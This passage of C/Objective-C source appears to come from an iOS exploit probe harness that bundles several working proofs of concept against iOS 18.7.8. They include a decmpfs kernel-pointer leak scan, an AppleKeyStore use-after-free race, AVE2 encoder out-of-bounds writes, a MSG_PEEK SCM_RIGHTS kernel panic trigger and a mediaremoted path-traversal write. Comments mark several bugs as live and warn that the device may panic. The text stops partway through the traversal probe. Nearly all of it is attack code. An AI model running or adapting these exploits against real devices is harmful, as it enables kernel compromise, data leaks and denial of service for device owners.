    uint32_t a=1,b=0;
    for(size_t i=0;i<n;i++){a=(a+p[i])%65521;b=(b+a)%65521;}
    return (b<<16)|a;
}

static dz_buf dz_chunked(size_t unc, int chunks, size_t produce)
{
    dz_buf out={0};
    dz_le32(&out,0x636D7066); dz_le32(&out,4); dz_le64(&out,unc);
    dz_buf payload={0}; dz_rep(&payload,0x41,produce);
    dz_buf z={0}; dz_put(&z,0x78); dz_put(&z,0x01);
    size_t off=0;
    if(payload.n==0) dz_cat(&z,"\x01\x00\x00\xFF\xFF",5);
    while(off<payload.n){
        size_t take=payload.n-off<65535?payload.n-off:65535;
        dz_put(&z,off+take>=payload.n?0x01:0x00);
        dz_le16(&z,(uint16_t)take); dz_le16(&z,(uint16_t)~take);
        dz_cat(&z,payload.d+off,take); off+=take;
    }
    dz_be32(&z,dz_adler(payload.d,payload.n));
    uint32_t offsets[16]; uint32_t run=0;
    for(int i=0;i<chunks;i++){offsets[i]=run;run+=(uint32_t)(1+z.n);}
    offsets[chunks]=run;
    for(int i=0;i<=chunks;i++) dz_le32(&out,offsets[i]);
    for(int i=0;i<chunks;i++){dz_put(&out,0x00);dz_cat(&out,z.d,z.n);}
    free(payload.d); free(z.d);
    return out;
}

static void decmpfs_zlib_probe(void)
{
    log_line("[i] dz: CVE-2026-113910 decmpfs zlib under-produce start\n");
    char path[512];
    snprintf(path,sizeof(path),"%s/dz_probe.bin",
             NSTemporaryDirectory().UTF8String);
    static const struct { int chunks; size_t produce; } cfgs[] = {
        {4,65536},{4,4096},{8,1024},{2,1},{16,256}
    };
    int total_hits=0;
    for(int c=0;c<5;c++){
        size_t unc=(size_t)cfgs[c].chunks*65536;
        unlink(path);
        int fd=open(path,O_WRONLY|O_CREAT,0644);
        if(fd>=0){
            uint8_t z[4096]; memset(z,0x41,sizeof z);
            size_t left=unc<64?64:unc;
            while(left>0){size_t t=left<sizeof z?left:sizeof z;
                if(write(fd,z,t)!=(ssize_t)t)break; left-=t;}
            close(fd);
        }
        dz_buf p=dz_chunked(unc,cfgs[c].chunks,cfgs[c].produce);
        if(setxattr(path,"com.apple.decmpfs",p.d,p.n,0,0)!=0){
            sum_line("dz: setxattr fail cfg%d errno=%d",c,errno);
            free(p.d); continue;
        }
        FILE *f=fopen(path,"rb");
        long rb=0,hits=0;
        if(f){
            uint8_t chunk[65536]; size_t got;
            // stream-scan for kptrs (don't buffer whole file)
            long pos=0;
            while((got=fread(chunk,1,sizeof chunk,f))>0){
                rb+=got;
                for(size_t i=0;i+8<=got;i+=8){
                    uint64_t v; memcpy(&v,chunk+i,8);
                    if(v>=0xFFFFFFE000000000ULL){
                        hits++;
                        if(hits<=4)
                            log_line("[!] dz: kptr %#llx @%ld cfg%d\n",
                                (unsigned long long)v,pos+(long)i,c);
                    }
                }
                pos+=got;
            }
            fclose(f);
        }
        total_hits+=hits;
        sum_line("dz: cfg%d chunks=%d produce=%zu read=%ldB hits=%ld",
                 c,cfgs[c].chunks,cfgs[c].produce,rb,hits);
        free(p.d);
    }
    unlink(path);
    sum_line("dz: done total_kptr_hits=%d - PANIC=unlikely",total_hits);
    log_line("[i] dz: done hits=%d\n",total_hits);
}

// ===== CVE-2026-20637: AppleSEPKeyStore open/close UAF race =====
// 0xjohnnydev public PoC: IOCommandGate UAF via open/close race.
// 8 caller threads hammer sel0-15 while 4 closers IOServiceClose and
// main reopens 100k times. Patched 26.3 - check 18.x backport status;
// if live on 18.7.8 this is a clean kernel panic/UAF. May panic.
static volatile int aksr_stop;
static volatile unsigned long aksr_calls, aksr_opens;
static _Atomic io_connect_t aksr_conn;

static void *aksr_caller(void *arg)
{
    while (!aksr_stop) {
        io_connect_t c = atomic_load(&aksr_conn);
        if (c == IO_OBJECT_NULL) { sched_yield(); continue; }
        for (uint32_t sel = 0; sel < 16; sel++) {
            uint64_t sc[6] = {0,0,0,0,0,0};
            uint32_t oc = 0;
            IOConnectCallMethod(c, sel, sc, 6, NULL, 0,
                                NULL, NULL, NULL, &oc);
            __sync_fetch_and_add(&aksr_calls, 1);
        }
    }
    return NULL;
}

static void *aksr_closer(void *arg)
{
    while (!aksr_stop) {
        io_connect_t c = atomic_load(&aksr_conn);
        if (c != IO_OBJECT_NULL) {
            IOServiceClose(c);
            atomic_store(&aksr_conn, IO_OBJECT_NULL);
        }
        sched_yield();
    }
    return NULL;
}

static void aks_race_probe(void)
{
    log_line("[i] aksr: CVE-2026-20637 AKS open/close UAF start\n");
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("AppleKeyStore"));
    if (!svc) {
        sum_line("aksr: AppleKeyStore not found");
        log_line("[i] aksr: service missing\n");
        return;
    }
    aksr_stop = 0;
    aksr_calls = aksr_opens = 0;
    atomic_store(&aksr_conn, IO_OBJECT_NULL);
    pthread_t th[12];
    int nth = 0;
    for (int i = 0; i < 8; i++)
        pthread_create(&th[nth++], NULL, aksr_caller, NULL);
    for (int i = 0; i < 4; i++)
        pthread_create(&th[nth++], NULL, aksr_closer, NULL);

    // main: reopen storm with mixed types
    for (int i = 0; i < 20000 && !aksr_stop; i++) {
        io_connect_t c = IO_OBJECT_NULL;
        uint32_t type = (i % 4 == 0) ? 0x2022 :
                        (i % 4 == 1) ? 0xbeef :
                        (i % 4 == 2) ? 0 : 1;
        if (IOServiceOpen(svc, mach_task_self(), type, &c) == KERN_SUCCESS
            && c != IO_OBJECT_NULL) {
            io_connect_t old = atomic_exchange(&aksr_conn, c);
            if (old != IO_OBJECT_NULL) IOServiceClose(old);
            __sync_fetch_and_add(&aksr_opens, 1);
        }
        if ((i & 0x3FF) == 0) sched_yield();
    }
    for (int t = 0; t < 5 && !aksr_stop; t++) {
        sleep(1);
        sum_line("aksr: opens=%lu calls=%lu",
                 aksr_opens, aksr_calls);
    }
    aksr_stop = 1;
    for (int i = 0; i < nth; i++) pthread_join(th[i], NULL);
    io_connect_t c = atomic_exchange(&aksr_conn, IO_OBJECT_NULL);
    if (c != IO_OBJECT_NULL) IOServiceClose(c);
    IOObjectRelease(svc);
    sum_line("aksr: done opens=%lu calls=%lu - PANIC=hit",
             aksr_opens, aksr_calls);
    log_line("[i] aksr: done\n");
}

// ===== CVE-2026-112705: AVE2 huge-res OOB write (Lak453 PoC) =====
// VTCompressionSession H.264 32768x16384 + BGRA pixelbuffer (no IOSurface)
// -> dart-ave PTE-invalid write fault, kernel panic 2/2 on iOS 26.0.
// Public API only. Fixed 26.7.2/18.7.10 -> LIVE on 18.7.8. May panic.
static void ave_res_probe(void)
{
    log_line("[i] averes: CVE-2026-112705 32768x16384 probe start\n");
    VTCompressionSessionRef s = NULL;
    OSStatus st = VTCompressionSessionCreate(
        kCFAllocatorDefault, 32768, 16384, kCMVideoCodecType_H264,
        NULL, NULL, NULL, ave_alpha_cb, NULL, &s);
    if (st != noErr || !s) {
        sum_line("averes: create fail st=%d", (int)st);
        log_line("[i] averes: create fail\n");
        return;
    }
    VTSessionSetProperty(s, kVTCompressionPropertyKey_RealTime,
                         kCFBooleanTrue);
    OSStatus ps = VTCompressionSessionPrepareToEncodeFrames(s);
    sum_line("averes: prepare st=%d", (int)ps);

    // BGRA pixelbuffer WITHOUT IOSurface attrs (the trigger combo)
    CVPixelBufferRef pb = NULL;
    NSDictionary *attrs = @{
        (id)kCVPixelBufferPixelFormatTypeKey:
            @(kCVPixelFormatType_32BGRA),
        (id)kCVPixelBufferWidthKey: @32768,
        (id)kCVPixelBufferHeightKey: @16384,
    };
    CVReturn cr = CVPixelBufferCreate(kCFAllocatorDefault, 32768, 16384,
        kCVPixelFormatType_32BGRA,
        (__bridge CFDictionaryRef)attrs, &pb);
    sum_line("averes: pb create %d", (int)cr);
    if (cr == kCVReturnSuccess && pb) {
        log_line("[i] averes: ENCODING 32768x16384 BGRA frame - PANIC ZONE\n");
        VTCompressionSessionEncodeFrame(s, pb,
            CMTimeMake(0, 30), kCMTimeInvalid, NULL, NULL, NULL);
        VTCompressionSessionCompleteFrames(s, kCMTimeInvalid);
        CVPixelBufferRelease(pb);
    }
    VTCompressionSessionInvalidate(s);
    CFRelease(s);
    sum_line("averes: done - kernel alive");
    log_line("[i] averes: done\n");
}

// ===== CVE-2026-64747 AppleAVE2 wire-format probe (macOS PoC -> iOS 18.7.8) =====
// macOS 26.6 / AppleAVE2 905.x wire format is RE'd in CVE-2026-64747 repo:
//   sel1 create  = 0x920-byte struct, version @+0x28, encType @+0x918
//   sel4 config  = 0x1a0a0-byte struct, w/h @+0xd90/+0xd94, mode-5 knobs
//                  @+0x2f64/+0x2f68/+0x2f74, views/layers @+0x3130/+0x312c
// iOS 18.7.x ABI is different (hidgate CandProbe / 18.7.2 kext RE):
//   AppleAVE2Driver sel1 Open    = 0x6e0-byte struct, version @+0x28,
//                                  VideoParams w/h @+0x698/+0x69c
//   sel4 Prepare = 0x2df70-byte struct, sel5 Start = 0x2df70 -> 0x2d0
// The iOS kext version is NOT the macOS 905.x string; try registry
// CFBundleVersion first, then plausible 803.7x values.
#define AVE2IOS_OPEN_IN    0x6e0u
#define AVE2IOS_OPEN_OUT   0x28u
#define AVE2IOS_PREP_IN    0x2df70u
#define AVE2IOS_PREP_OUT   0x20u
#define AVE2IOS_START_IN   0x2df70u
#define AVE2IOS_START_OUT  0x2d0u
#define AVE2IOS_OFF_W      0x698u
#define AVE2IOS_OFF_H      0x69cu

static kern_return_t ave2_64747_cfg4(io_connect_t conn, const void *in, size_t insz,
                                     int use_async, unsigned char *out, size_t *outsz,
                                     const char *tag)
{
    if (!use_async) {
        kern_return_t kr = IOConnectCallStructMethod(conn, AVE2_SEL_CONFIGURE,
                                                     in, insz, out, outsz);
        uint32_t st = (*outsz >= 0x1c) ? *(uint32_t *)(out + 0x18) : 0xdeadbeefu;
        printf("[i] ave64747: %s sync kr=0x%x outsz=0x%zx st=0x%x\n",
               tag, kr, *outsz, st);
        return kr;
    }
    mach_port_t wake = MACH_PORT_NULL;
    kern_return_t mkr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wake);
    if (mkr != KERN_SUCCESS) {
        printf("[i] ave64747: %s async wake alloc kr=0x%x\n", tag, mkr);
        return mkr;
    }
    uint64_t aref[8];
    memset(aref, 0, sizeof(aref));
    aref[0] = (uint64_t)wake;
    kern_return_t kr = IOConnectCallAsyncStructMethod(conn, AVE2_SEL_CONFIGURE, wake,
                                                      aref, 1, in, insz, out, outsz);
    usleep(80000); // let the async trap land before the next variant
    mach_port_deallocate(mach_task_self(), wake);
    printf("[i] ave64747: %s async kr=0x%x outsz=0x%zx (st unreliable async)\n",
           tag, kr, *outsz);
    return kr;
}

static void ave2_64747_probe(void)
{
    printf("[i] ave64747: CVE-2026-64747 wire probe start\n");
    sum_line("ave64747: wire probe start");

    // ---- service discovery: exact names first, then class-name scan ----
    static const char *names[] = {
        "AppleAVE2Driver", "AppleAVE2", "AppleAVE2UserClient", "AVEDriver",
    };
    io_service_t svc = 0;
    io_connect_t conn = 0;
    const char *svc_name = NULL;
    char svc_name_buf[128]; memset(svc_name_buf, 0, sizeof(svc_name_buf));
    kern_return_t open_kr = KERN_FAILURE;
    for (unsigned n = 0; n < sizeof(names)/sizeof(names[0]) && !conn; n++) {
        io_service_t cand = iosvc_find(names[n]);
        if (!cand) {
            printf("[i] ave64747: service %s not found\n", names[n]);
            continue;
        }
        open_kr = IOServiceOpen(cand, mach_task_self(), 1, &conn);
        printf("[i] ave64747: open %s type=1 kr=0x%x conn=%u\n",
               names[n], open_kr, conn);
        if (open_kr == KERN_SUCCESS && conn) {
            svc = cand; svc_name = names[n];
        } else {
            IOObjectRelease(cand);
            conn = 0;
        }
    }
    if (!conn) {
        io_iterator_t it = 0;
        if (IOServiceGetMatchingServices(kIOMainPortDefault,
                IOServiceMatching("IOService"), &it) == KERN_SUCCESS && it) {
            io_service_t e;
            while ((e = IOIteratorNext(it)) != 0) {
                if (svc) { IOObjectRelease(e); continue; } // drain iterator cleanly
                io_name_t cname; memset(cname, 0, sizeof(cname));
                BOOL match = NO;
                if (IOObjectGetClass(e, cname) == KERN_SUCCESS) {
                    NSString *cls = [NSString stringWithUTF8String:cname];
                    match = ([cls rangeOfString:@"AVE" options:NSCaseInsensitiveSearch].location != NSNotFound ||
                             [cls rangeOfString:@"AVD" options:NSCaseInsensitiveSearch].location != NSNotFound);
                }
                if (!match) { IOObjectRelease(e); continue; }
                open_kr = IOServiceOpen(e, mach_task_self(), 1, &conn);
                printf("[i] ave64747: class-scan %s type=1 kr=0x%x conn=%u\n",
                       cname, open_kr, conn);
                if (open_kr == KERN_SUCCESS && conn) {
                    svc = e;
                    snprintf(svc_name_buf, sizeof(svc_name_buf), "%s", cname);
                    svc_name = svc_name_buf;
                } else {
                    IOObjectRelease(e);
                    conn = 0;
                }
            }
            IOObjectRelease(it);
        }
    }
    if (!conn || !svc) {
        printf("[i] ave64747: no usable AppleAVE2 userclient (last open kr=0x%x)\n", open_kr);
        sum_line("ave64747: open failed kr=0x%x", open_kr);
        return;
    }
    printf("[i] ave64747: opened via %s conn=%u\n", svc_name ? svc_name : "?", conn);
    sum_line("ave64747: open ok via %s conn=%u", svc_name ? svc_name : "?", conn);

    // ---- version discovery: registry property, then plausible kext versions ----
    char regver[64]; memset(regver, 0, sizeof(regver));
    static const CFStringRef pkeys[] = {
        CFSTR("CFBundleVersion"), CFSTR("BundleVersion"), CFSTR("Version"),
        CFSTR("IOKitVersion"), CFSTR("AppleAVE2Version"),
    };
    for (unsigned i = 0; i < sizeof(pkeys)/sizeof(pkeys[0]) && !regver[0]; i++) {
        CFTypeRef v = IORegistryEntryCreateCFProperty(svc, pkeys[i],
                                                    kCFAllocatorDefault, 0);
        if (!v) continue;
        if (CFGetTypeID(v) == CFStringGetTypeID()) {
            CFStringGetCString((CFStringRef)v, regver, sizeof(regver),
                               kCFStringEncodingUTF8);
        } else if (CFGetTypeID(v) == CFNumberGetTypeID()) {
            double d = 0;
            if (CFNumberGetValue((CFNumberRef)v, kCFNumberDoubleType, &d))
                snprintf(regver, sizeof(regver), "%.0f", d);
        }
        CFRelease(v);
    }
    if (regver[0])
        printf("[i] ave64747: registry version=%s\n", regver);
    else
        printf("[i] ave64747: registry version not found; using guesses\n");

    const char *candv[10]; int ncv = 0;
    if (regver[0]) candv[ncv++] = regver;
    static const char *gv[] = {
        "803.73.1", "803.73.2", "803.73.3", "803.71.1", "803.63.3",
        "905.40.1", "1.0",
    };
    for (unsigned i = 0; i < sizeof(gv)/sizeof(gv[0]) && ncv < 10; i++) {
        int dup = 0;
        for (int j = 0; j < ncv; j++)
            if (!strcmp(candv[j], gv[i])) { dup = 1; break; }
        if (!dup) candv[ncv++] = gv[i];
    }
    printf("[i] ave64747: version candidates (%d):", ncv);
    for (int i = 0; i < ncv; i++) printf(" %s", candv[i]);
    printf("\n");

    static const struct { int32_t w, h; const char *tag; } dims[] = {
        { 64656, 8080, "lrb5-64656x8080" },
        { 65424, 8080, "lrb5-65424x8080" },
        { 65424, 5264, "lrb5-alt-65424x5264" },
        { 46341, 46341, "ios-over-int32max" },
        { 8192,  8192,  "control-8192" },
    };
    static const struct { int32_t w, h; const char *tag; } ios_dims[] = {
        { 64656, 8080, "ios-open-64656x8080" },
        { 46341, 46341, "ios-open-46341x46341" },
        { 1920,  1080,  "ios-open-1080p" },
    };

    // ---- iOS 18.7.x ABI first: sel1 Open (0x6e0) carries dims @+0x698/+0x69c ----
    int ios_open_ok = 0;
    uint64_t ios_cookie = 0;
    {
        uint8_t *oin = calloc(1, AVE2IOS_OPEN_IN);
        if (!oin) { printf("[i] ave64747: calloc ios-open failed\n"); goto ave64747_done; }
        uint8_t oout[AVE2IOS_OPEN_OUT];
        for (int vi = 0; vi < ncv && !ios_open_ok; vi++) {
            for (unsigned di = 0; di < sizeof(ios_dims)/sizeof(ios_dims[0]) && !ios_open_ok; di++) {
                memset(oin, 0, AVE2IOS_OPEN_IN);
                memset(oout, 0, sizeof(oout));
                size_t vl = strlen(candv[vi]); if (vl > 14) vl = 14;
                memcpy(oin + AVE2_OFF_VERSION, candv[vi], vl);
                // NB: iOS open is only 0x6e0 bytes - the macOS log-index field
                // at +0x808 does NOT exist here. Keep the rest zeroed.
                wr32(oin, AVE2IOS_OFF_W, (uint32_t)ios_dims[di].w);
                wr32(oin, AVE2IOS_OFF_H, (uint32_t)ios_dims[di].h);
                // +0x38 flag / +0xa8 substruct are UNKNOWN; leave zeroed.
                size_t osz = sizeof(oout);
                kern_return_t kr = IOConnectCallStructMethod(conn, AVE2_SEL_CREATE,
                                                             oin, AVE2IOS_OPEN_IN,
                                                             oout, &osz);
                uint32_t st = (osz >= 0x1c) ? *(uint32_t *)(oout + 0x18) : 0xdeadbeefu;
                if (osz >= 8) ios_cookie = *(uint64_t *)oout;
                printf("[i] ave64747: ios-open v=%s %s -> kr=0x%x osz=0x%zx st=0x%x cookie=0x%llx\n",
                       candv[vi], ios_dims[di].tag, kr, osz, st,
                       (unsigned long long)ios_cookie);
                if (kr == KERN_SUCCESS) ios_open_ok = 1;
            }
        }
        free(oin);
    }
    if (ios_open_ok) {
        printf("[i] ave64747: iOS open accepted cookie=0x%llx -> prepare/start\n",
               (unsigned long long)ios_cookie);
        sum_line("ave64747: ios open ok cookie=0x%llx", (unsigned long long)ios_cookie);

        // sel4 Prepare = 0x2df70. Width/height offset is not fully RE'd on iOS;
        // try the open-param offset (+0x698/+0x69c) and the macOS absolute
        // offset (+0xd90/+0xd94) as the two plausible VideoParams homes.
        uint8_t *prep = calloc(1, AVE2IOS_PREP_IN);
        if (!prep) { printf("[i] ave64747: calloc ios-prep failed\n"); goto ave64747_done; }
        uint8_t pout[AVE2IOS_PREP_OUT];
        static const struct { uint32_t wo, ho; const char *tag; } poffs[] = {
            { AVE2IOS_OFF_W, AVE2IOS_OFF_H, "ios-off-698" },
            { AVE2_OFF_WIDTH, AVE2_OFF_HEIGHT, "mac-off-d90" },
        };
        int prep_ok = 0;
        for (int sync = 0; sync < 2 && !prep_ok; sync++) {
            for (unsigned di = 0; di < sizeof(dims)/sizeof(dims[0]) && !prep_ok; di++) {
                for (unsigned pi = 0; pi < sizeof(poffs)/sizeof(poffs[0]) && !prep_ok; pi++) {
                    // keep async attempts to the iOS-likely offset to bound calls
                    if (sync && pi != 0) continue;
                    memset(prep, 0, AVE2IOS_PREP_IN);
                    memset(pout, 0, sizeof(pout));
                    wr32(prep, poffs[pi].wo, (uint32_t)dims[di].w);
                    wr32(prep, poffs[pi].ho, (uint32_t)dims[di].h);
                    size_t osz = sizeof(pout);
                    char tag[96];
                    snprintf(tag, sizeof(tag), "ios-prep-%s %s %s",
                             sync ? "async" : "sync", dims[di].tag, poffs[pi].tag);
                    kern_return_t kr = ave2_64747_cfg4(conn, prep, AVE2IOS_PREP_IN,
                                                       sync, pout, &osz, tag);
                    if (kr == KERN_SUCCESS) prep_ok = 1;
                }
            }
        }
        if (prep_ok) {
            // sel5 Start shares the prepare input size but has a 0x2d0 output.
            memset(prep, 0, AVE2IOS_START_IN);
            wr32(prep, AVE2IOS_OFF_W, 64656);
            wr32(prep, AVE2IOS_OFF_H, 8080);
            uint8_t sout[AVE2IOS_START_OUT]; memset(sout, 0, sizeof(sout));
            size_t osz = sizeof(sout);
            kern_return_t kr = IOConnectCallStructMethod(conn, AVE2_SEL_CONFIGURE + 1,
                                                         prep, AVE2IOS_START_IN,
                                                         sout, &osz);
            printf("[i] ave64747: ios-start sel5 kr=0x%x osz=0x%zx\n", kr, osz);
        } else {
            printf("[i] ave64747: ios prepare did not return KERN_SUCCESS\n");
        }
        free(prep);
    } else {
        // ---- macOS 905.x ABI fallback: sel1 create 0x920 -> sel4 configure 0x1a0a0 ----
        uint8_t *cin = calloc(1, AVE2_CREATE_IN);
        if (!cin) { printf("[i] ave64747: calloc mac-create failed\n"); goto ave64747_done; }
        uint8_t cout[AVE2_CREATE_OUT];
        int mac_ok = 0;
        uint64_t cookie = 0, cid = 0;
        uint32_t cstatus = 0xffffffff;
        uint64_t logidx = 0x100000;
        for (int vi = 0; vi < ncv && !mac_ok; vi++) {
            for (uint32_t enc = 1; enc <= 3 && !mac_ok; enc++) {
                for (int var = 0; var < 2 && !mac_ok; var++) {
                    memset(cin, 0, AVE2_CREATE_IN);
                    memset(cout, 0, sizeof(cout));
                    cookie = 0; cid = 0; cstatus = 0xffffffff;
                    size_t vl = strlen(candv[vi]); if (vl > 14) vl = 14;
                    memcpy(cin + AVE2_OFF_VERSION, candv[vi], vl);
                    wr64(cin, AVE2_OFF_LOGIDX, logidx++);
                    wr32(cin, AVE2_OFF_LOGLEVEL, 1);
                    wr32(cin, AVE2_OFF_LOGCOUNT, 1);
                    wr32(cin, AVE2_OFF_ENCTYPE, enc);
                    if (var) wr32(cin, 0x38, 1); // PoC variant: create-params flag
                    size_t cosz = sizeof(cout);
                    kern_return_t ckr = IOConnectCallStructMethod(conn, AVE2_SEL_CREATE,
                                                                   cin, AVE2_CREATE_IN,
                                                                   cout, &cosz);
                    if (cosz >= 0x20) {
                        memcpy(&cookie, cout, 8);
                        memcpy(&cstatus, cout + 0x18, 4);
                        if (cosz >= 0x28) memcpy(&cid, cout + 0x20, 8);
                    }
                    printf("[i] ave64747: mac-create v=%s enc=%u var=%d -> kr=0x%x osz=0x%zx st=0x%x cookie=0x%llx id=0x%llx\n",
                           candv[vi], enc, var, ckr, cosz, cstatus,
                           (unsigned long long)cookie, (unsigned long long)cid);
                    if (ckr == KERN_SUCCESS && cstatus == 0) mac_ok = 1;
                }
            }
        }
        free(cin);
        if (!mac_ok) {
            printf("[i] ave64747: no session create succeeded; skipping configure\n");
            sum_line("ave64747: create failed - no configure");
        } else {
            printf("[i] ave64747: mac create ok cookie=0x%llx -> configure sel4\n",
                   (unsigned long long)cookie);
            sum_line("ave64747: mac create ok cookie=0x%llx", (unsigned long long)cookie);
            uint8_t *cfg = calloc(1, AVE2_CFG_IN);
            if (!cfg) { printf("[i] ave64747: calloc mac-cfg failed\n"); goto ave64747_done; }
            uint8_t o4[AVE2_CFG_OUT];
            for (unsigned di = 0; di < sizeof(dims)/sizeof(dims[0]); di++) {
                for (int sync = 0; sync < 2; sync++) {
                    memset(cfg, 0, AVE2_CFG_IN);
                    memset(o4, 0, sizeof(o4));
                    wr64(cfg, AVE2_OFF_DATACNT, 0);
                    wr64(cfg, 0x18, 0);
                    wr64(cfg, 0x20, 0);
                    wr32(cfg, AVE2_OFF_PRIORITY, 0);
                    wr32(cfg, AVE2_OFF_WIDTH, (uint32_t)dims[di].w);
                    wr32(cfg, AVE2_OFF_HEIGHT, (uint32_t)dims[di].h);
                    wr32(cfg, AVE2_OFF_SLICES, 1);
                    wr32(cfg, AVE2_OFF_ENC_ECHO, 1);
                    // HEVC 10-bit multipass / mode-5 knobs from ave2_wire.h
                    wr32(cfg, AVE2_OFF_P6, 2);      // chroma 4:2:0
                    wr32(cfg, AVE2_OFF_P8, 10);     // 10-bit
                    cfg[AVE2_OFF_P9FLAG] = 0;       // bit0 = 0
                    wr32(cfg, AVE2_OFF_NUMLAYERS, 1);
                    wr32(cfg, AVE2_OFF_NUMVIEWS, 1);
                    wr32(cfg, AVE2_OFF_SUBLAYERS, 0);
                    wr32(cfg, AVE2_OFF_CHROMAFMT, 0); // valid value UNKNOWN on iOS
                    size_t o4sz = sizeof(o4);
                    char tag[96];
                    snprintf(tag, sizeof(tag), "mac-cfg-%s %s",
                             sync ? "async" : "sync", dims[di].tag);
                    ave2_64747_cfg4(conn, cfg, AVE2_CFG_IN, sync, o4, &o4sz, tag);
                }
            }
            // Defensive retry: completely zeroed configure struct once.
            memset(cfg, 0, AVE2_CFG_IN);
            memset(o4, 0, sizeof(o4));
            size_t o4sz = sizeof(o4);
            ave2_64747_cfg4(conn, cfg, AVE2_CFG_IN, 1, o4, &o4sz, "mac-cfg-async-zeroed");
            free(cfg);
        }
    }

ave64747_done:
    IOServiceClose(conn);
    IOObjectRelease(svc);
    sum_line("ave64747: done - kernel alive");
    printf("[i] ave64747: done\n");
}

// ===== MSG_PEEK SCM_RIGHTS shared-cluster zeroing -> kernel panic =====
// recvmsg(MSG_PEEK) on AF_UNIX + SCM_RIGHTS(70+ fds) uses m_copy() which
// shares the M_EXT cluster; sopeek_scm_rights() zeroes fileglob pointers
// in the SHARED cluster. Next recvmsg -> unp_externalize ->
// fg_removeuipc_mark(NULL) -> lck_mtx_lock_spin(NULL) -> PAN.
// Unprivileged, no entitlements. From baraakh30/apple-lol (on-device
// verified panic on iOS 26.3.1). Fixed ~iOS 26.4 — may or may not be
// backported to 18.x; TEST. LAST probe — WILL PANIC if vulnerable.
#define MSGPEEK_NUM_FDS 80
static void msgpeek_probe(void)
{
    log_line("[i] msgpeek: SCM_RIGHTS cluster-zero panic probe start\n");
    sum_line("msgpeek: SCM_RIGHTS probe start");

    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) {
        sum_line("msgpeek: socketpair errno=%d", errno);
        return;
    }
    int fds[MSGPEEK_NUM_FDS];
    int got = 0;
    for (int i = 0; i < MSGPEEK_NUM_FDS; i++) {
        fds[i] = open("/dev/null", O_RDONLY);
        if (fds[i] < 0) break;
        got++;
    }
    printf("[i] msgpeek: got %d fds\n", got);
    if (got < 40) {
        sum_line("msgpeek: only %d fds - abort", got);
        for (int i = 0; i < got; i++) close(fds[i]);
        close(sv[0]); close(sv[1]);
        return;
    }

    char data = 'X';
    struct iovec iov = { &data, 1 };
    size_t cmsg_size = CMSG_SPACE(got * sizeof(int));
    char *ctrl = calloc(1, cmsg_size);
    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov; msg.msg_iovlen = 1;
    msg.msg_control = ctrl; msg.msg_controllen = cmsg_size;
    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_SOCKET;
    cm->cmsg_type = SCM_RIGHTS;
    cm->cmsg_len = CMSG_LEN(got * sizeof(int));
    memcpy(CMSG_DATA(cm), fds, got * sizeof(int));

    ssize_t sent = sendmsg(sv[0], &msg, 0);
    printf("[i] msgpeek: sendmsg=%zd errno=%d\n", sent, errno);
    free(ctrl);
    if (sent < 0) {
        sum_line("msgpeek: sendmsg failed errno=%d", errno);
        for (int i = 0; i < got; i++) close(fds[i]);
        close(sv[0]); close(sv[1]);
        return;
    }

    char rbuf[64], rctrl[4096];
    struct iovec riov = { rbuf, sizeof(rbuf) };
    struct msghdr rmsg;
    memset(&rmsg, 0, sizeof(rmsg));
    rmsg.msg_iov = &riov; rmsg.msg_iovlen = 1;
    rmsg.msg_control = rctrl; rmsg.msg_controllen = sizeof(rctrl);

    ssize_t peeked = recvmsg(sv[1], &rmsg, MSG_PEEK);
    printf("[i] msgpeek: MSG_PEEK=%zd (cluster corrupted if bug live)\n",
           peeked);

    // consume -> fg_removeuipc_mark(NULL) -> PAN if vulnerable
    memset(&rmsg, 0, sizeof(rmsg));
    rmsg.msg_iov = &riov; rmsg.msg_iovlen = 1;
    rmsg.msg_control = rctrl; rmsg.msg_controllen = sizeof(rctrl);
    printf("[i] msgpeek: consuming (panic expected if vulnerable)...\n");
    ssize_t cons = recvmsg(sv[1], &rmsg, 0);
    printf("[i] msgpeek: consume=%zd - NO PANIC, bug not present\n", cons);

    for (int i = 0; i < got; i++) close(fds[i]);
    close(sv[0]); close(sv[1]);
    sum_line("msgpeek: survived consume=%zd", cons);
}

// ===== CVE-2026-43723: mediaremoted playback-session path traversal =====
// Fixed iOS 26.6 -> LIVE on 18.7.8. MRMediaRemoteSendCommand(136) with
// crafted protobuf session data -> mediaremoted writes attacker data to
// attacker path (traversal). Runs as mobile (NOT root — Apple's advisory
// wrong). PoCs: rooootdev/n-days + baraakh30/apple-lol StageNeg1_MR.
static NSData *mr_pb_field(int field, NSData *payload)
{
    uint8_t tag = (uint8_t)((field << 3) | 2);
    NSMutableData *d = [NSMutableData dataWithBytes:&tag length:1];
    uint64_t len = payload.length;
    while (len >= 0x80) {
        uint8_t b = (uint8_t)((len & 0x7f) | 0x80);
        [d appendBytes:&b length:1]; len >>= 7;
    }
    uint8_t b = (uint8_t)len;
    [d appendBytes:&b length:1];
    [d appendData:payload];
    return d;
}

static void mediaremoted_probe(void)
{
    log_line("[i] mrd: CVE-2026-43723 mediaremoted traversal probe start\n");
    sum_line("mrd: mediaremoted probe start");

    void *h = dlopen("/System/Library/PrivateFrameworks/MediaRemote.framework/MediaRemote",
                     RTLD_NOW);
    if (!h) {
        // iOS may keep it in a different path
        h = dlopen("/System/Library/PrivateFrameworks/MediaRemote.framework",
                   RTLD_NOW);
    }
    if (!h) { sum_line("mrd: MediaRemote dlopen failed"); return; }
    typedef void (*send_fn)(NSInteger, NSDictionary *, dispatch_queue_t,
                            void (^)(NSDictionary *));
    send_fn fn = (send_fn)dlsym(RTLD_DEFAULT, "MRMediaRemoteSendCommand");
    if (!fn) { sum_line("mrd: MRMediaRemoteSendCommand missing"); return; }

    // target: file inside our own tmp via traversal (harmless test)
    NSString *tmp = NSTemporaryDirectory();
    NSString *marker = [tmp stringByAppendingPathComponent:@"mrd_pwned.txt"];
    // traversal identifier: climb out of mediaremoted's cwd-relative base
    NSString *identifier = @"../../../../../../..";
    identifier = [identifier stringByAppendingString:marker.pathExtension
        ? [@"/" stringByAppendingString:marker.lastPathComponent] : @""];
    // simpler: absolute-ish traversal to /tmp target
    const char *target = "/tmp/avetest_mrd_marker";
    char ident[1024];
    snprintf(ident, sizeof(ident),
             "../../../../../../..%s", target);

    NSString *payloadStr = @"AVETEST-MRD-WRITE-OK\n";
    NSData *payload = [payloadStr dataUsingEncoding:NSUTF8StringEncoding];
